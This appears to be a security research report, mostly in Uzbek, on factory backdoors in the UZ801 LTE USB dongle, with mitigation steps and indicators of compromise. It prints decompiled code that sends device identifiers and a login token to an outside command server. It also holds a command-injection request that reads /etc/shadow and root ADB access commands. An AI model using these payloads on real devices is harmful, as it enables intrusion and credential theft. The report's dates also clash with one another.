# UZ801 LTE Dongle Backdoor Research

> Security research: Chinese backdoors in UZ801 4G LTE USB Dongle

## 1. Muqaddima

### 1.1 Tadqiqot maqsadi

Ushbu hisobot O'zbekiston bozorlarida keng tarqalgan **UZ801 4G LTE USB dongle** qurilmasining xavfsizlik tahlili natijalarini taqdim etadi. Tadqiqot davomida qurilma firmware'ida bir qator jiddiy xavfsizlik zaifliklariklar aniqlandi, jumladan ishlab chiqaruvchi tomonidan ataylab joylashtirilgan backdoorlar.

### 1.2 Tadqiqot metodologiyasi

Tadqiqotda quyidagi usullar qo'llanildi:

| Bosqich | Metodologiya |
|---------|--------------|
| **Firmware ekstraktsiyasi** | ADB orqali APK va system fayllarni olish |
| **Statik tahlil** | JADX dekompilyatsiya, source code review |
| **Dinamik tahlil** | Tarmoq trafigini monitoring, API endpoint sinovi |
| **Infratuzilma tahlili** | C2 server reconnaissance, DNS/IP tahlili |

### 1.3 Mas'uliyatli oshkor qilish

Ushbu hisobot **mas'uliyatli oshkor qilish** (responsible disclosure) tamoyillariga muvofiq tayyorlangan. Qurilma ishlab chiqaruvchisi bilan bog'lanish urinishlari muvaffaqiyatsiz yakunlandi, chunki kompaniya veb-saytida xavfsizlik muammolarini xabar qilish uchun aloqa ma'lumotlari mavjud emas.

---

## 2. Qurilma profili

### 2.1 Umumiy ma'lumot

**UZ801** (ichki model nomi **UFI003**) - bu SIM karta orqali 4G LTE tarmog'iga ulanib, WiFi hotspot sifatida ishlaydigan USB modem. Qurilma O'zbekiston bozorlarida 50,000-150,000 so'm narxda sotiladi va keng foydalanuvchi auditoriyasiga ega.

### 2.2 Apparat ta'minoti

```
┌─────────────────────────────────────────────────────────┐
│                 APPARAT TA'MINOTI                       │
├─────────────────────────────────────────────────────────┤
│  SoC (chipset)      │ Qualcomm MSM8916 (Snapdragon 410)│
│  CPU                │ ARM Cortex-A53, 4 yadro, 1.2 GHz │
│  RAM                │ 512 MB LPDDR3                    │
│  Flesh xotira       │ 4 GB eMMC                        │
│  Modem              │ Qualcomm MDM9x07 (LTE Cat 4)     │
│  WiFi               │ 802.11 b/g/n, 2.4 GHz            │
│  USB                │ USB 2.0 Type-A                   │
└─────────────────────────────────────────────────────────┘
```

### 2.3 Dasturiy ta'minot

```
┌─────────────────────────────────────────────────────────┐
│                 DASTURIY TA'MINOT                       │
├─────────────────────────────────────────────────────────┤
│  Operatsion tizim   │ Android 4.4.4 (KitKat)           │
│  Kernel             │ Linux 3.10.28-perf               │
│  Build type         │ userdebug                        │
│  Signing keys       │ test-keys                        │
│  SELinux            │ Permissive                       │
│  Baseband           │ UFI003 v03 20221124              │
│  Web server         │ NanoHTTPD (Java)                 │
│  Build user         │ huanghonghuan@elinksrv3          │
│  Build date         │ 2025-02-26 16:53:46 CST          │
└─────────────────────────────────────────────────────────┘
```

### 2.4 Tarmoq konfiguratsiyasi

```
┌─────────────────────────────────────────────────────────┐
│                 TARMOQ INTERFEYSLARI                    │
├─────────────────────────────────────────────────────────┤
│  LTE interface      │ rmnet_data0 (10.x.x.x/30)        │
│  WiFi AP            │ bridge1 (192.168.100.1/24)       │
│  Default SSID       │ 4G-UFI-XXXX                      │
│  Web panel          │ http://192.168.100.1:8000        │
│  ADB TCP port       │ 10242 (autentifikatsiyasiz)      │
└─────────────────────────────────────────────────────────┘
```

---

## 3. Topilmalar

### 3.1 Topilmalar xulosasi

Tadqiqot davomida **12 ta alohida xavfsizlik zaiflik** aniqlandi. Ulardan **6 tasi KRITIK**, **4 tasi YUQORI**, va **2 tasi O'RTA** jiddiylik darajasiga ega.

### 3.2 Zaifliklar klasifikatsiyasi

| ID | Nomi | Jiddiylik | CVSS 3.1 | Turi |
|----|------|-----------|----------|------|
| UZ801-01 | C2 HTTP Beacon | KRITIK | 9.8 | Backdoor |
| UZ801-02 | C2 MQTT Control | KRITIK | 9.8 | Backdoor |
| UZ801-03 | Remote Reboot | KRITIK | 9.1 | Backdoor |
| UZ801-04 | Remote Factory Reset | KRITIK | 9.1 | Backdoor |
| UZ801-05 | Remote Credential Change | KRITIK | 9.1 | Backdoor |
| UZ801-06 | Ping Command Injection | KRITIK | 9.8 | RCE |
| UZ801-07 | AT Command Power Down | YUQORI | 7.5 | DoS |
| UZ801-08 | AT Command Factory Reset | YUQORI | 7.5 | DoS |
| UZ801-09 | Unauthenticated Network ADB | YUQORI | 8.1 | Unauthorized Access |
| UZ801-10 | GPS SUPL Data Exfiltration | YUQORI | 7.5 | Privacy |
| UZ801-11 | Remote Bandwidth Throttling | O'RTA | 5.3 | DoS |
| UZ801-12 | WeChat WiFi API Exposure | O'RTA | 5.3 | Privacy |

### 3.3 Hardcoded credentials

| ID | Maqsad | Qiymat | Joylashuv |
|----|--------|--------|-----------|
| CRED-01 | Web admin | `admin` | persist.web.login.password |
| CRED-02 | WiFi PSK | `1234567890` | persist.cpe.wifi.pword |
| CRED-03 | WiFi PSK (alt) | `RERLNK1234567` | hostapd.conf |
| CRED-04 | IMEI change | `zxcvbn` | Web UI JavaScript |
| CRED-05 | SIM switch | `zx` | persist.ufi.ft.simswitchpword |

---

## 4. Texnik tahlil

### 4.1 C2 (Command & Control) infratuzilmasi

#### 4.1.1 Infratuzilma arxitekturasi

Qurilma ishga tushgandan so'ng avtomatik ravishda Xitoyda joylashgan C2 serveriga ulanadi. Bu ulanish foydalanuvchi roziligisiz va bilimisiz amalga oshiriladi.

```
┌──────────────────┐          ┌─────────────────────────────────┐
│                  │          │      C2 INFRATUZILMASI          │
│   UZ801 Dongle   │          │                                 │
│   (O'zbekiston)  │──────────│  Domain: imei.elinktek.cn       │
│                  │   HTTPS  │  IP: 47.98.201.48               │
│                  │   :8090  │  Hosting: Alibaba Cloud         │
│                  │          │  Location: Hangzhou, Xitoy      │
│                  │──────────│                                 │
│                  │   MQTT   │  ASN: AS37963                   │
│                  │   :1883  │  Organization: Alibaba (China)  │
│                  │          │                                 │
└──────────────────┘          └─────────────────────────────────┘
```

#### 4.1.2 C2 server DNS ma'lumotlari

```
Domain:         imei.elinktek.cn
IPv4:           47.98.201.48
Registrar:      Alibaba Cloud Computing Ltd.
Name Servers:   dns9.hichina.com, dns10.hichina.com
Created:        2018-xx-xx
Location:       Hangzhou, Zhejiang, China
```

#### 4.1.3 Tarmoq protokollari

Qurilma ikki xil protokol orqali C2 server bilan aloqa qiladi:

**HTTP Beacon (Port 8090):**
- Har 24 soatda (86,400,000 ms) qurilma holati yuboriladi
- Endpoint: `/wa/v2/reportIMEI`
- Method: POST
- Content-Type: application/json

**MQTT Real-time Control (Port 1883):**
- Doimiy ulanish (persistent connection)
- Topic format: `device/{IMEI}`
- QoS: 0 (at most once)

### 4.2 Ma'lumot eksfiltratsiyasi

#### 4.2.1 Yuborilayotgan ma'lumotlar

Qurilma C2 serverga quyidagi ma'lumotlarni yuboradi:

```json
{
  "startupMark": 7921908,
  "timeStamp": "1733270400000",
  "webVersion": "WEB_V1.0.343#",
  "imei": "868593071706076",
  "iccid": "89998071100011444347",
  "deviceSn": "100000017F3682",
  "mac": "5c:a0:02:45:b8:22",
  "custProj": "UFI003",
  "sysVersion": "UFI003S_V03_ZX_DD_250226",
  "ssidVisible": "1",
  "uniqueId": "4517156b",
  "loginToken": "ad30413f-c950-4aee-8295-65df443c5650",
  "hwVersion": "HW1.3",
  "modelType": "UFI003",
  "ssid": "4G-UFI-B822",
  "cpuId": ""
}
```

#### 4.2.2 Ma'lumotlar tasnifi

| Ma'lumot | Turi | Maxfiylik darajasi |
|----------|------|-------------------|
| IMEI | Qurilma identifikatori | Yuqori |
| ICCID | SIM karta identifikatori | Yuqori |
| MAC Address | Tarmoq identifikatori | O'rta |
| deviceSn | Seriya raqami | O'rta |
| loginToken | Autentifikatsiya tokeni | Kritik |
| ssid | WiFi tarmoq nomi | Past |
| WiFi Password* | Tarmoq paroli | Kritik |

*WiFi paroli alohida so'rov bilan olinishi mumkin*

#### 4.2.3 C2 server javobi

```json
{
  "state": 0,
  "msg": "匹配成功",
  "obj": {
    "startupMark": 0,
    "deviceSn": "100000017F3682",
    "uniqueId": "4517156b",
    "loginToken": "ad30413f-c950-4aee-8295-65df443c5650",
    "ssid": "4G-UFI-B822",
    "action": "",
    "loginPassword": "",
    "wifiPassword": "",
    "simSwitchPassword": "",
    "mtpEnabled": "0",
    "limitedSpeed": 0,
    "httpInterval": 86400000,
    "interval": 5000000,
    "mqttClientId": "",
    "mqttPassword": ""
  }
}
```

**Muhim:** `action`, `loginPassword`, va `wifiPassword` maydonlari orqali server qurilmani masofadan boshqarishi mumkin.

### 4.3 Backdoor tahlili

#### 4.3.1 UZ801-01: C2 HTTP Beacon

**Fayl:** `com/wowi/nanoweb/ElinkDeviceAuthManager.java`

**Zaif kod:**

```java
// Line 52: Hardcoded C2 server URL
private final String url_http = 
    "http://imei.elinktek.cn:8090/wa/v2/reportIMEI";

// Line 143-148: HTTP POST request to C2
HttpPost httpPost = new HttpPost(
    "http://imei.elinktek.cn:8090/wa/v2/reportIMEI"
);
httpPost.setEntity(new StringEntity(jSONObject.toString(), "UTF-8"));
httpPost.setHeader("Content-type", "application/json");
HttpResponse httpResponseExecute = new DefaultHttpClient()
    .execute(httpPost, new BasicHttpContext());
```

**Ta'sir:** Qurilma har 24 soatda foydalanuvchi ma'lumotlarini Xitoyga yuboradi.

#### 4.3.2 UZ801-02: C2 MQTT Control

**Fayl:** `com/wowi/nanoweb/mqtt/ElinkMqttManager.java`

**Zaif kod:**

```java
// Line 22: Hardcoded MQTT broker
public static String HOST = "tcp://imei.elinktek.cn:1883";

// Line 25-26: Dynamic topic based on IMEI
public static String PUBLISH_TOPIC = "";
public static String SUBSCRIBE_TOPIC = "";

// Line 57-59: Subscribe to device-specific topic
Log.e(TAG, "subscribe topic::" + SUBSCRIBE_TOPIC);
this.topic = new String[]{SUBSCRIBE_TOPIC};

// Line 80: Establish subscription
this.client.subscribe(this.topic);
```

**Ta'sir:** Real-time masofadan boshqarish imkoniyati.

#### 4.3.3 UZ801-03/04: Remote Reboot/Factory Reset

**Fayl:** `com/wowi/nanoweb/ElinkDeviceAuthManager.java`

**Zaif kod:**

```java
// Line 176-188: Process server commands
String string6 = jSONObject2.getString("action");

if ("reboot".equals(string6)) {
    Log.e(TAG, "====action reboot=======");
    Intent intent = new Intent(ACTION_CPE_REBOOT);
    application.sendBroadcast(intent);
}

if ("factory-reset".equals(string6)) {
    Log.e(TAG, "====action factory-reset=======");
    Intent intent2 = new Intent(ACTION_CPE_FACTORYRESET);
    application2.sendBroadcast(intent2);
}
```

**Ta'sir:** Server ixtiyoriy vaqtda qurilmani o'chirishi yoki barcha sozlamalarni tozalashi mumkin.

#### 4.3.4 UZ801-05: Remote Credential Change

**Fayl:** `com/wowi/nanoweb/ElinkDeviceAuthManager.java`

**Zaif kod:**

```java
// Line 161-169: Remote password change
String string3 = jSONObject2.getString("loginPassword");
if (!TextUtils.isEmpty(string3)) {
    Config.inst().putString("password", string3);
}

String string5 = jSONObject2.getString("wifiPassword");
if (!TextUtils.isEmpty(string5)) {
    map.put("wifiPassword", string5);
    new WechatWifiInfoApi().modifyWifi(map);
}
```

**Ta'sir:** Admin va WiFi parollarini masofadan o'zgartirish.

#### 4.3.5 UZ801-06: Ping Command Injection (RCE)

**Fayl:** `com/wowi/nanoweb/services/field/wan/InternetState.java`

**Zaif kod:**

```java
// Line 58: VULNERABLE - User input directly in shell command
public static boolean isNodeReachable(String str) {
    try {
        Process processExec = Runtime.getRuntime().exec(
            "ping -c 1 " + str  // NO SANITIZATION!
        );
        // ...
    }
}
```

**Exploitation:**

```http
POST /api/json HTTP/1.1
Host: 192.168.100.1:8000
Content-Type: application/x-www-form-urlencoded

fid=setFields&pingAddress1=8.8.8.8;id;cat /etc/shadow
```

**Ta'sir:** Autentifikatsiyalangan foydalanuvchi (default: admin/admin) ixtiyoriy shell buyruqlarni bajarishi mumkin.

#### 4.3.6 UZ801-09: Unauthenticated Network ADB

**Property:** `persist.adb.tcp.port=10242`

```bash
# Ulanish (parolsiz)
$ adb connect 192.168.100.1:10242
connected to 192.168.100.1:10242

# Root shell
$ adb shell id
uid=0(root) gid=0(root) context=u:r:shell:s0
```

**Ta'sir:** WiFi tarmog'idagi har qanday shaxs qurilmaga root huquqi bilan kirishi mumkin.

#### 4.3.7 UZ801-10: GPS SUPL Data Exfiltration

**Fayl:** `/system/etc/gps.conf`

```properties
SUPL_HOST=221.176.0.55
SUPL_PORT=7275
```

**IP ma'lumotlari:**
```
IP:           221.176.0.55
Organization: China Mobile Communications Corporation
Location:     Beijing, China
ASN:          AS9808 China Mobile
```

**Ta'sir:** GPS joylashuv ma'lumotlari Xitoy serverlariga yuboriladi.

---

## 5. Ta'sir tahlili

### 5.1 Foydalanuvchilar uchun xavflar

#### 5.1.1 Shaxsiy maxfiylik

| Xavf | Ta'sir | Ehtimollik |
|------|--------|------------|
| Joylashuvni kuzatish | GPS orqali real-time tracking | Yuqori |
| Aloqa metadata | Qaysi saytlarga kirish, qachon | Yuqori |
| Credential o'g'irlash | WiFi, admin parollari | Yuqori |
| Qurilma identifikatsiyasi | IMEI, MAC orqali profiling | Yuqori |

#### 5.1.2 Xavfsizlik xavflari

| Xavf | Ta'sir | Ehtimollik |
|------|--------|------------|
| Man-in-the-Middle | Trafik interceptsiyasi | O'rta |
| Tarmoqqa kirish | ADB orqali lateral movement | Yuqori |
| Service disruption | Masofadan o'chirish | Yuqori |
| Data destruction | Factory reset | Yuqori |

### 5.2 Tashkilotlar uchun xavflar

| Sektor | Xavf darajasi | Potensial ta'sir |
|--------|---------------|------------------|
| Davlat idoralari | 🔴 KRITIK | Maxfiy ma'lumotlar sizib chiqishi |
| Harbiy | 🔴 KRITIK | Joylashuv va aloqa ma'lumotlari |
| Moliya | 🟠 YUQORI | Tranzaksiya ma'lumotlari |
| Tibbiyot | 🟠 YUQORI | Bemor maxfiyligi |
| Biznes | 🟠 YUQORI | Tijoriy sirlar |
| Jurnalistika | 🟠 YUQORI | Manbalar xavfsizligi |

### 5.3 Hujum stsenariylari

#### Stsenariy A: Ommaviy kuzatuv (Mass Surveillance)

```
┌─────────────┐    ┌──────────────┐    ┌─────────────────┐
│ C2 Server   │───▶│ All UZ801    │───▶│ GPS coordinates │
│ (Xitoy)     │    │ devices in UZ│    │ User behavior   │
│             │    │              │    │ Network metadata│
└─────────────┘    └──────────────┘    └─────────────────┘
```

#### Stsenariy B: Maqsadli hujum (Targeted Attack)

```
1. Maqsad IMEI ni aniqlash
      ↓
2. C2 orqali qurilmaga ulanish
      ↓
3. WiFi parolini o'zgartirish
      ↓
4. Tarmoqqa kirish (ADB)
      ↓
5. Lateral movement
      ↓
6. Ma'lumotlarni o'g'irlash
```

#### Stsenariy C: Infratuzilma sabotaji

```
1. Kritik tashkilotdagi UZ801 larni aniqlash
      ↓
2. MQTT orqali bir vaqtda buyruq yuborish
      ↓
3. action="factory-reset"
      ↓
4. Barcha qurilmalar ishdan chiqadi
```

---

## 6. Geografik tarqalish

### 6.1 O'zbekistonda tarqalish

| Hudud | Taxminiy soni | Asosiy sotish kanallari |
|-------|---------------|------------------------|
| Toshkent | 5,000+ | Malika, elektronika do'konlari |
| Viloyatlar | 5,000+ | Mahalliy bozorlar |
| Online | 2,000+ | Olx.uz, Uzum.uz |
| **Jami** | **~12,000+** | |

### 6.2 Jahon miqyosida

Xuddi shu firmware platformasi bilan qurilmalar:

| Brend | Model | Tarqalish |
|-------|-------|-----------|
| UFI | 4G Pocket WiFi | Global |
| Generic | LTE USB Dongle | AliExpress, Alibaba |
| OEM | Turli nomlar | Osiyo, Afrika, Sharqiy Yevropa |

---

## 7. Mitigatsiya

### 7.1 Darhol choralar

#### 7.1.1 Root huquqini olish

```bash
# 1. USB debug yoqish (brauzerda)
http://192.168.100.1/usbdebug.html

# 2. ADB orqali ulanish
adb connect 192.168.100.1:10242

# 3. Root tekshirish
adb shell id
# uid=0(root) gid=0(root)
```

#### 7.1.2 C2 serverlarni bloklash

```bash
# /system yozish uchun ochish
adb shell "mount -o remount,rw /system"

# Hosts faylga qo'shish
adb shell "cat >> /system/etc/hosts << EOF
127.0.0.1 imei.elinktek.cn
127.0.0.1 47.98.201.48
127.0.0.1 221.176.0.55
EOF"

# Himoyalash
adb shell "mount -o remount,ro /system"
```

#### 7.1.3 Firewall qoidalari

```bash
# C2 IP bloklash
adb shell "iptables -A OUTPUT -d 47.98.201.48 -j DROP"

# MQTT bloklash
adb shell "iptables -A OUTPUT -p tcp --dport 1883 -j DROP"

# HTTP API bloklash
adb shell "iptables -A OUTPUT -p tcp --dport 8090 -j DROP"

# SUPL bloklash
adb shell "iptables -A OUTPUT -d 221.176.0.55 -j DROP"
```

#### 7.1.4 Doimiy himoya (boot script)

```bash
adb shell "mount -o remount,rw /system"

adb shell "cat > /system/etc/init.d/99block_c2 << 'EOF'
#!/system/bin/sh
# C2 Backdoor Mitigation Script
# Report: UZ-2024-001

sleep 30

# Block C2 IP
iptables -A OUTPUT -d 47.98.201.48 -j DROP

# Block C2 Ports
iptables -A OUTPUT -p tcp --dport 1883 -j DROP
iptables -A OUTPUT -p tcp --dport 8090 -j DROP

# Block SUPL
iptables -A OUTPUT -d 221.176.0.55 -j DROP

log -t C2MITIGATION 'Backdoor mitigation active'
EOF"

adb shell "chmod 755 /system/etc/init.d/99block_c2"
adb shell "mount -o remount,ro /system"
```

### 7.2 Uzoq muddatli choralar

| Chora | Murakkablik | Samaradorlik |
|-------|-------------|--------------|
| C2 bloklash | Past | Yuqori |
| Parollarni o'zgartirish | Past | O'rta |
| ADB o'chirish | Past | Yuqori |
| Alternativ firmware | Yuqori | Juda yuqori |
| Qurilmani almashtirish | Past | Juda yuqori |

### 7.3 Tashkilotlar uchun tavsiyalar

1. **Inventarizatsiya:** Tarmoqdagi barcha UZ801 qurilmalarni aniqlash
2. **Izolyatsiya:** Kritik tarmoqlardan ajratish
3. **Monitoring:** C2 IP va portlarga trafikni kuzatish
4. **Siyosat:** Noma'lum USB qurilmalarni taqiqlash
5. **Xabardorlik:** Xodimlarni ogohlantirish

---

## 8. Xulosa

### 8.1 Asosiy topilmalar

1. **UZ801 qurilmasi zavod darajasida backdoorlar bilan keladi.** Bu tasodifiy xato emas, balki ataylab joylashtirilgan josuslik infratuzilmasi.

2. **Barcha foydalanuvchi ma'lumotlari Xitoyga yuboriladi.** IMEI, SIM ma'lumotlari, GPS joylashuv, WiFi parollari - barchasi C2 serverga uzatiladi.

3. **Qurilma masofadan to'liq boshqarilishi mumkin.** Reboot, factory reset, parol o'zgartirish - barchasi server buyrug'i bilan amalga oshiriladi.

4. **Xavfsizlik mexanizmlari ataylab o'chirilgan.** SELinux Permissive rejimda, ADB parolsiz ochiq, test-keys bilan imzolangan.

5. **Command injection zaiflik mavjud.** Autentifikatsiyalangan foydalanuvchi (default parol bilan) ixtiyoriy kod bajarishi mumkin.

### 8.2 Tavsiyalar

| Maqsadli auditoriya | Tavsiya |
|---------------------|---------|
| **Oddiy foydalanuvchilar** | C2 ni bloklang yoki qurilmani almashting |
| **IT mutaxassislar** | Tarmoqni skanerlang, UZ801 larni izolyatsiya qiling |
| **Tashkilotlar** | Xavfsizlik siyosatini yangilang, xodimlarni o'rgating |
| **Davlat organlari** | Import nazoratini kuchaytiring, standartlar ishlab chiqing |

---

## 9. Qo'shimchalar

### 9.1 IOC (Indicators of Compromise)

#### Tarmoq indikatorlari

| Turi | Qiymat | Tavsif |
|------|--------|--------|
| Domain | imei.elinktek.cn | C2 server |
| IPv4 | 47.98.201.48 | C2 IP (Alibaba Cloud) |
| IPv4 | 221.176.0.55 | SUPL server (China Mobile) |
| Port | 8090/tcp | HTTP API |
| Port | 1883/tcp | MQTT |
| Port | 10242/tcp | ADB |

#### Fayl indikatorlari

| Fayl | SHA256 | Tavsif |
|------|--------|--------|
| cpeweb.apk | [hash] | Web server + backdoor |
| atfwd.apk | [hash] | AT command handler |

### 9.2 MITRE ATT&CK mapping

| Taktika | Texnika | ID |
|---------|---------|-----|
| Initial Access | Supply Chain Compromise | T1195 |
| Persistence | Boot or Logon Scripts | T1037 |
| Collection | Data from Local System | T1005 |
| Exfiltration | Exfiltration Over C2 Channel | T1041 |
| Command and Control | Standard Application Layer Protocol | T1071 |

### 9.3 Foydalanilgan vositalar

- ADB (Android Debug Bridge) v1.0.41
- JADX v1.4.7 (APK decompiler)
- Wireshark v4.0 (Tarmoq tahlili)
- Burp Suite Community (HTTP tahlili)
- nmap v7.94 (Port scanning)

### 9.4 Manbalar

- [OpenStick Project](https://github.com/OpenStick)
- [UZ801 Community Research](https://github.com/u0d7i/uz801)
- [OpenWrt](https://openwrt.org)
- Qualcomm MSM8916 Technical Documentation
- Android 4.4.4 Security Bulletin

---

## 10. Hisobot ma'lumotlari

| Maydon | Qiymat |
|--------|--------|
| **Hisobot raqami** | UZ-2026-001 |
| **Versiya** | 1.0 |
| **Sana** | 2024-12-04 |
| **Muallif** | Security Researcher |
| **Tekshiruvchi** | - |
| **Litsenziya** | CC BY 4.0 |

---

## Javobgarlikdan voz kechish

Ushbu hisobot faqat **xavfsizlik tadqiqoti va ta'lim maqsadlarida** tayyorlangan. Muallif ushbu ma'lumotlardan noqonuniy maqsadlarda foydalanish natijalarida yuzaga keladigan har qanday zarar uchun **javobgar emas**.

Hisobotdagi barcha texnik ma'lumotlar **mas'uliyatli oshkor qilish** tamoyillariga muvofiq taqdim etilgan va foydalanuvchilarni mavjud xavflardan himoya qilishga qaratilgan.

---

## Repository & Evidence

All evidence files, decompiled source code, and C2 analysis are available at:

**GitHub:** https://github.com/BlackHatExploitation/uz801-backdoor-research

### Evidence Files

| File | Description |
|------|-------------|
| [evidence/C2_VULNERABILITIES.md](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/evidence/C2_VULNERABILITIES.md) | C2 Server Vulnerability Analysis |
| [evidence/C2_LIVE_RESPONSE.json](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/evidence/C2_LIVE_RESPONSE.json) | Live C2 API Response |
| [evidence/MQTT_CREDENTIALS.json](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/evidence/MQTT_CREDENTIALS.json) | Extracted MQTT Credentials |
| [evidence/C2_DOMAIN_RESEARCH.md](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/evidence/C2_DOMAIN_RESEARCH.md) | Elinktek Company Research |
| [decompiled/ElinkDeviceAuthManager.java](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/decompiled/ElinkDeviceAuthManager.java) | C2 Backdoor Source Code |
| [decompiled/ElinkMqttManager.java](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/decompiled/ElinkMqttManager.java) | MQTT Client Source Code |
| [decompiled/InternetState.java](https://github.com/BlackHatExploitation/uz801-backdoor-research/blob/main/decompiled/InternetState.java) | Command Injection Vulnerability |